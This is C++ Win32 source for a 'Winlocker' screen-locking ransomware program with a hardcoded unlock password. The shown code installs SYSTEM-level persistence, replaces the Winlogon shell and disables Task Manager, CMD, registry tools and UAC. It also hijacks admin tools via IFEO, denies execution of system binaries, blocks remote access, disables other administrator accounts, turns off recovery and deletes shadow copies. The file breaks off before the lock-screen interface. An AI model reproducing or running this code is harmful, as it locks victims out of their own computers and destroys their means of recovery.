// main.cpp — Winlocker C++ Win32
// Build: MSVC v143, C++17, /MT, Subsystem Windows
// Target: Windows 10/11, x86 / x64 / ARM64
// Password: 4999283859393

#include <windows.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <bcrypt.h>
#include <wtsapi32.h>
#include <string>
#include <vector>
#include <random>
#include <cwchar>
#include <cstdio>
#include <ctime>
#include <cstdarg>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "wtsapi32.lib")

// ============================================================
// CONFIG
// ============================================================
static const wchar_t* UNLOCK_PASSWORD = L"4999283859393";
static const wchar_t* SVC_NAME        = L"WinSvcHost";
static const wchar_t* TASK_ONLOGON    = L"WinSvcHost";
static const wchar_t* TASK_ONSTART    = L"WinSvcHostBoot";
static const wchar_t* REG_ROOT        = L"SOFTWARE\\Microsoft\\VantaWinlocker";
static const wchar_t* REG_BACKUP_SUB  = L"SOFTWARE\\Microsoft\\VantaWinlocker\\backup";

static std::wstring g_InstallDir;
static std::wstring g_ExePath;
static std::wstring g_LogPath;
static std::wstring g_BypassLog;
static bool g_Recovering = false;
static int  g_Attempts = 0;

// forward decls
static void Log(const wchar_t* fmt, ...);
static void BypassLog(const wchar_t* fmt, ...);

// ============================================================
// UTIL — string, path, random
// ============================================================
static std::wstring RandomName()
{
    wchar_t buf[16];
    static const wchar_t chars[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    std::mt19937 rng((unsigned)GetTickCount64() ^ (unsigned)(uintptr_t)&buf);
    for (int i = 0; i < 12; i++) buf[i] = chars[rng() % 36];
    buf[12] = 0;
    return buf;
}

static std::wstring GetProgramDataDir()
{
    wchar_t buf[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_COMMON_APPDATA, nullptr, 0, buf)))
        return buf;
    return L"C:\\ProgramData";
}

static std::wstring GetModulePath()
{
    wchar_t buf[MAX_PATH];
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    return buf;
}

static void EnsureDir(const std::wstring& path)
{
    std::wstring cur;
    for (wchar_t c : path)
    {
        cur += c;
        if (c == L'\\') CreateDirectoryW(cur.c_str(), nullptr);
    }
    CreateDirectoryW(path.c_str(), nullptr);
}

static void WriteFileAppend(const std::wstring& path, const std::wstring& text)
{
    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
        nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD wr = 0;
    SetFilePointer(h, 0, nullptr, FILE_END);
    WriteFile(h, text.c_str(), (DWORD)(text.size() * sizeof(wchar_t)), &wr, nullptr);
    CloseHandle(h);
}

static void Log(const wchar_t* fmt, ...)
{
    if (g_LogPath.empty()) return;
    wchar_t body[2048];
    va_list ap; va_start(ap, fmt);
    vswprintf(body, 2048, fmt, ap);
    va_end(ap);
    SYSTEMTIME st; GetLocalTime(&st);
    wchar_t line[2304];
    swprintf(line, 2304, L"[%04d-%02d-%02d %02d:%02d:%02d] %s\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, body);
    WriteFileAppend(g_LogPath, line);
}

static void BypassLog(const wchar_t* fmt, ...)
{
    if (g_BypassLog.empty()) return;
    wchar_t body[2048];
    va_list ap; va_start(ap, fmt);
    vswprintf(body, 2048, fmt, ap);
    va_end(ap);
    SYSTEMTIME st; GetLocalTime(&st);
    wchar_t line[2304];
    swprintf(line, 2304, L"[%04d-%02d-%02d %02d:%02d:%02d] %s\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, body);
    WriteFileAppend(g_BypassLog, line);
}

// ============================================================
// REGISTRY helpers
// ============================================================
static bool RegSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_SZ,
        (const BYTE*)value.c_str(), (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static bool RegSetDword(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static std::wstring RegGetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const wchar_t* def = L"")
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &k) != ERROR_SUCCESS) return def;
    wchar_t buf[4096]; DWORD sz = sizeof(buf); DWORD type = 0;
    LSTATUS r = RegQueryValueExW(k, name, nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(k);
    if (r != ERROR_SUCCESS || type != REG_SZ) return def;
    return buf;
}

static void RegDeleteValueSafe(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS)
    {
        RegDeleteValueW(k, name);
        RegCloseKey(k);
    }
}

static void RegDeleteKeyTreeSafe(HKEY hive, const wchar_t* sub)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_ALL_ACCESS, &k) == ERROR_SUCCESS)
    {
        RegDeleteTreeW(k, nullptr);
        RegCloseKey(k);
        RegDeleteKeyW(hive, sub);
    }
}

static void BackupAndSet(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0;
        DWORD savedSize = sizeof(saved);
        DWORD savedType = 0;
        LSTATUS check = RegQueryValueExW(bk, L"__saved__", nullptr, &savedType,
            (BYTE*)&saved, &savedSize);
        if (check != ERROR_SUCCESS)
        {
            HKEY ok;
            if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &ok) == ERROR_SUCCESS)
            {
                DWORD old = 0, sz = sizeof(old), type = 0;
                if (RegQueryValueExW(ok, name, nullptr, &type, (BYTE*)&old, &sz) == ERROR_SUCCESS)
                    RegSetValueExW(bk, L"value_dword", 0, REG_DWORD, (BYTE*)&old, sizeof(old));
                RegCloseKey(ok);
            }
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetDword(hive, sub, name, value);
}

static void RestoreDword(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    DWORD old = 0, sz = sizeof(old), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_dword", nullptr, &type, (BYTE*)&old, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetDword(hive, sub, name, old);
    else
        RegDeleteValueSafe(hive, sub, name);
}

static void BackupAndSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, sz = sizeof(saved), type = 0;
        if (RegQueryValueExW(bk, L"__saved__", nullptr, &type, (BYTE*)&saved, &sz) != ERROR_SUCCESS)
        {
            std::wstring old = RegGetStr(hive, sub, name, L"");
            if (!old.empty())
                RegSetValueExW(bk, L"value_str", 0, REG_SZ, (BYTE*)old.c_str(),
                    (DWORD)((old.size() + 1) * sizeof(wchar_t)));
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetStr(hive, sub, name, value);
}

static void RestoreStr(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    wchar_t buf[4096]; DWORD sz = sizeof(buf), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_str", nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetStr(hive, sub, name, buf);
}

// ============================================================
// PROCESS helpers
// ============================================================
static bool IsProcessRunning(const wchar_t* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe = { sizeof(pe) };
    bool found = false;
    if (Process32FirstW(snap, &pe))
    {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) { found = true; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return found;
}

static void KillProcessesByName(const wchar_t* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe))
    {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0)
            {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h)
                {
                    TerminateProcess(h, 1);
                    WaitForSingleObject(h, 2000);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

// Run a hidden process; returns exit code
static DWORD RunHidden(const std::wstring& cmdline)
{
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring c = cmdline;
    if (!CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return (DWORD)-1;
    WaitForSingleObject(pi.hProcess, 30000);
    DWORD ec = 0;
    GetExitCodeProcess(pi.hProcess, &ec);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return ec;
}

// Run and capture output
static std::wstring RunCapture(const std::wstring& cmdline)
{
    SECURITY_ATTRIBUTES sa = { sizeof(sa), nullptr, TRUE };
    HANDLE rPipe, wPipe;
    if (!CreatePipe(&rPipe, &wPipe, &sa, 0)) return L"";
    SetHandleInformation(rPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = wPipe;
    si.hStdError = wPipe;
    PROCESS_INFORMATION pi = {};
    std::wstring c = cmdline;
    std::wstring out;

    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, TRUE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
    {
        CloseHandle(wPipe);
        char buf[4096]; DWORD rd = 0;
        while (ReadFile(rPipe, buf, sizeof(buf) - 1, &rd, nullptr) && rd > 0)
        {
            buf[rd] = 0;
            int wlen = MultiByteToWideChar(CP_OEMCP, 0, buf, rd, nullptr, 0);
            if (wlen > 0)
            {
                std::wstring w(wlen, 0);
                MultiByteToWideChar(CP_OEMCP, 0, buf, rd, &w[0], wlen);
                out += w;
            }
        }
        WaitForSingleObject(pi.hProcess, 30000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    CloseHandle(rPipe);
    return out;
}

// ============================================================
// SERVICE / TASKS
// ============================================================
static void InstallPersistence()
{
    if (!g_ExePath.empty())
    {
        std::wstring runKey = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
        BackupAndSetStr(HKEY_LOCAL_MACHINE, runKey.c_str(), SVC_NAME, g_ExePath);
    }

    wchar_t cmd[2048];
    swprintf(cmd, 2048, L"sc.exe create %s binPath= \"%s\" start= auto obj= \"LocalSystem\"",
        SVC_NAME, g_ExePath.c_str());
    RunHidden(cmd);
    swprintf(cmd, 2048, L"sc.exe failure %s reset= 0 actions= restart/1000/restart/1000/restart/1000", SVC_NAME);
    RunHidden(cmd);
    swprintf(cmd, 2048, L"sc.exe start %s", SVC_NAME);
    RunHidden(cmd);

    swprintf(cmd, 2048, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
        TASK_ONLOGON, g_ExePath.c_str());
    RunHidden(cmd);
    swprintf(cmd, 2048, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
        TASK_ONSTART, g_ExePath.c_str());
    RunHidden(cmd);
    Log(L"persistence installed");
}

static void EnsurePersistence()
{
    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONLOGON);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
            TASK_ONLOGON, g_ExePath.c_str());
        RunHidden(cmd);
    }
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONSTART);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
            TASK_ONSTART, g_ExePath.c_str());
        RunHidden(cmd);
    }
    swprintf(cmd, 1024, L"sc.exe query %s", SVC_NAME);
    if (RunHidden(cmd) != 0)
        InstallPersistence();
}

// ============================================================
// WINLOGON
// ============================================================
static void ReplaceWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"explorer.exe");
    std::wstring oldUserinit = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit",
        L"C:\\Windows\\system32\\userinit.exe,");

    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    RegSetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", oldShell);
    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    RegSetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", oldUserinit);

    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", g_ExePath);
    std::wstring ui = g_ExePath + L",C:\\Windows\\system32\\userinit.exe,";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", ui);
    Log(L"winlogon replaced");
}

static void RestoreWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", L"explorer.exe");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", oldShell);

    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    std::wstring oldUi = RegGetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value",
        L"C:\\Windows\\system32\\userinit.exe,");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", oldUi);
}

// ============================================================
// POLICIES
// ============================================================
struct PolicyEntry { const wchar_t* key; const wchar_t* val; DWORD value; };
static const PolicyEntry g_Policies[] = {
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCMD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoLogoff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableLockWorkstation", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableLUA", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"FilterAdministratorToken", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoRun", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoTrayContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoWinKeys", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFileMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoClose", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoDesktop", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"HideClock", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoControlPanel", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetTaskbar", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFind", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoStartMenuSubFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"StartMenuLogOff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoChangeStartMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewOnDrive", 1 },
};

static void ApplyPolicies()
{
    for (auto& p : g_Policies)
        BackupAndSet(HKEY_LOCAL_MACHINE, p.key, p.val, p.value);
    Log(L"policies applied");
}

static void RestorePolicies()
{
    for (auto& p : g_Policies)
        RestoreDword(HKEY_LOCAL_MACHINE, p.key, p.val);
    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_BACKUP_SUB);
}

// ============================================================
// IFEO
// ============================================================
static const wchar_t* g_IfeoTargets[] = {
    L"regedit.exe", L"regedt32.exe", L"cmd.exe", L"powershell.exe", L"pwsh.exe",
    L"taskmgr.exe", L"msconfig.exe", L"mmc.exe", L"gpedit.msc", L"secpol.msc",
    L"eventvwr.exe", L"services.msc", L"devmgmt.msc", L"diskmgmt.msc",
    L"compmgmt.msc", L"lusrmgr.msc", L"control.exe", L"taskkill.exe",
    L"shutdown.exe", L"wscript.exe", L"cscript.exe", L"mshta.exe", L"reg.exe",
    L"net.exe", L"net1.exe", L"sc.exe", L"powershell_ise.exe", L"wt.exe",
    L"bash.exe", L"wsl.exe", L"notepad.exe"
};

static void ApplyIfeo()
{
    std::wstring dbg = L"C:\\Windows\\System32\\rundll32.exe";
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        BackupAndSetStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger", dbg);
    }
    Log(L"ifeo applied");
}

static void RestoreIfeo()
{
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        RestoreStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
        RegDeleteValueSafe(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
    }
}

// ============================================================
// ACL
// ============================================================
static const wchar_t* g_AclTargets[] = {
    L"C:\\Windows\\System32\\regedit.exe",
    L"C:\\Windows\\System32\\taskmgr.exe",
    L"C:\\Windows\\System32\\cmd.exe",
    L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    L"C:\\Windows\\System32\\msconfig.exe",
    L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\lusrmgr.msc",
    L"C:\\Windows\\System32\\compmgmt.msc",
    L"C:\\Windows\\System32\\net.exe",
    L"C:\\Windows\\System32\\net1.exe",
    L"C:\\Windows\\System32\\sc.exe"
};

static void ApplyAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /deny \"Users:(X)\" /deny \"Everyone:(X)\"";
        RunHidden(cmd);
    }
    Log(L"acl applied");
}

static void RestoreAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /remove:d \"Users\" /remove:d \"Everyone\"";
        RunHidden(cmd);
    }
}

// ============================================================
// NETWORK / USER ACCOUNTS
// ============================================================
static void ApplyNetworkBlock()
{
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Terminal Server",
        L"fDenyTSConnections", 1);
    RunHidden(L"sc.exe config TermService start= disabled");
    RunHidden(L"sc.exe stop TermService");
    RunHidden(L"sc.exe config WinRM start= disabled");
    RunHidden(L"sc.exe config LanmanServer start= disabled");
    RunHidden(L"sc.exe config RemoteRegistry start= disabled");
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockSMB\" dir=in action=block protocol=TCP localport=445");
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockWinRM\" dir=in action=block protocol=TCP localport=5985,5986");
    Log(L"network blocked");
}

static void RestoreNetworkBlock()
{
    RunHidden(L"sc.exe config TermService start= demand");
    RunHidden(L"sc.exe start TermService");
    RunHidden(L"sc.exe config WinRM start= demand");
    RunHidden(L"sc.exe config LanmanServer start= auto");
    RunHidden(L"sc.exe config RemoteRegistry start= disabled");
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockSMB\"");
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockWinRM\"");
}

static void DisableOtherAdmins()
{
    std::wstring out = RunCapture(L"net localgroup Administrators");
    std::wstring current;
    wchar_t ubuf[256]; DWORD usz = 256;
    if (GetUserNameW(ubuf, &usz)) current = ubuf;

    std::wstring line;
    std::vector<std::wstring> names;
    for (size_t i = 0; i < out.size(); i++)
    {
        wchar_t c = out[i];
        if (c == L'\r') continue;
        if (c == L'\n') { names.push_back(line); line.clear(); }
        else line += c;
    }
    if (!line.empty()) names.push_back(line);

    bool inMembers = false;
    for (auto& l : names)
    {
        if (l.find(L"---") != std::wstring::npos) { inMembers = true; continue; }
        if (!inMembers) continue;
        std::wstring name = l;
        while (!name.empty() && (name.front() == L' ' || name.front() == L'\t')) name.erase(name.begin());
        while (!name.empty() && (name.back() == L' ' || name.back() == L'\t')) name.pop_back();
        if (name.empty()) continue;
        if (_wcsicmp(name.c_str(), current.c_str()) == 0) continue;
        if (_wcsicmp(name.c_str(), L"Administrator") == 0) continue;
        std::wstring cmd = L"net user \"" + name + L"\" /active:no";
        RunHidden(cmd);
        Log(L"disabled admin %s", name.c_str());
    }
}

// ============================================================
// BCD / HARDENING
// ============================================================
static void ApplyHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled No");
    RunHidden(L"bcdedit /set {current} bootstatuspolicy IgnoreAllFailures");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"bcdedit /timeout 0");
    RunHidden(L"bcdedit /deletevalue {current} safeboot");
    RunHidden(L"reagentc /disable");
    RunHidden(L"powercfg /h off");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power",
        L"HiberbootEnabled", 0);
    RunHidden(L"vssadmin delete shadows /all /quiet");
    Log(L"hardening applied");
}

static void RestoreHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled Yes");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"reagentc /enable");
    RunHidden(L"powercfg /h on");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power",
        L"HiberbootEnabled", 1);
}

// ============================================================
// SELF INSTALL
// ============================================================
static void InstallSelf()
{
    wchar_t src[MAX_PATH]; GetModuleFileNameW(nullptr, src, MAX_PATH);
    std::wstring s = src;
    if (_wcsicmp(s.c_str(), g_ExePath.c_str()) == 0) return;
    EnsureDir(g_InstallDir);
    if (GetFileAttributesW(g_ExePath.c_str()) == INVALID_FILE_ATTRIBUTES)
    {
        CopyFileW(src, g_ExePath.c_str(), FALSE);
        SetFileAttributesW(g_ExePath.c_str(), FILE_ATTRIBUTE_HIDDEN);
        std::wstring orig = g_ExePath + L".orig";
        CopyFileW(g_ExePath.c_str(), orig.c_str(), FALSE);
        SetFileAttributesW(orig.c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
    Log(L"installed to %s", g_ExePath.c_str());
}

// ============================================================
// HASH / INTEGRITY
// ============================================================
static std::wstring ComputeFileHash()
{
    HANDLE h = CreateFileW(g_ExePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return L"";
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    DWORD hashLen = 0, got = 0;
    std::vector<BYTE> buf(65536), hashBuf;
    std::wstring result;

    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, nullptr, 0) == 0)
    {
        BCryptGetProperty(alg, BCRYPT_HASH_LENGTH, (BYTE*)&hashLen, sizeof(hashLen), &got, 0);
        hashBuf.resize(hashLen);
        if (BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0) == 0)
        {
            DWORD rd = 0;
            while (ReadFile(h, buf.data(), (DWORD)buf.size(), &rd, nullptr) && rd > 0)
                BCryptHashData(hash, buf.data(), rd, 0);
            BCryptFinishHash(hash, hashBuf.data(), hashLen, 0);
            wchar_t hex[3];
            for (BYTE b : hashBuf) { swprintf(hex, 3, L"%02X", b); result += hex; }
            BCryptDestroyHash(hash);
        }
        BCryptCloseAlgorithmProvider(alg, 0);
    }
    CloseHandle(h);
    return result;
}

static void SaveHash()
{
    std::wstring h = ComputeFileHash();
    if (!h.empty()) RegSetStr(HKEY_LOCAL_MACHINE, REG_ROOT, L"Hash", h);
}

static void VerifyIntegrity()
{
    std::wstring stored = RegGetStr(HKEY_LOCAL_MACHINE, REG_ROOT, L"Hash", L"");
    if (stored.empty()) return;
    std::wstring cur = ComputeFileHash();
    if (!cur.empty() && cur != stored)
    {
        std::wstring orig = g_ExePath + L".orig";
        if (GetFileAttributesW(orig.c_str()) != INVALID_FILE_ATTRIBUTES)
        {
            CopyFileW(orig.c_str(), g_ExePath.c_str(), FALSE);
            Log(L"integrity: restored from .orig");
        }
    }
}

// ============================================================
// GLOBAL STATE — windows, hooks
// ============================================================
static HHOOK g_hKeyHook = nullptr;
static HHOOK g_hMouseHook = nullptr;
static HWND  g_hLocker = nullptr;
static HWND  g_hEdit = nullptr;
static HWND  g_hWarning = nullptr;
static HBRUSH g_hBlack = nullptr;
static HBRUSH g_hBlue = nullptr;
static HBRUSH g_hDarkRed = nullptr;
static HFONT g_hConsolasBig = nullptr;
static HFONT g_hConsolasMid = nullptr;
static HFONT g_hConsolasSmall = nullptr;
static HFONT g_hConsolasHuge = nullptr;
static std::wstring g_LoadingScript;
static int  g_LoadingPos = 0;
static int  g_LoadingPct = 0;
static bool g_LoadingDone = false;

static const int TIMER_TYPE_CHAR = 1;
static const int TIMER_PROGRESS = 2;
static const int TIMER_TRANSITION = 3;
static const int TIMER_WARN_CLOSE = 4;
static const int TIMER_RED_FRAME = 5;
static const int TIMER_HEAL = 6;

// ============================================================
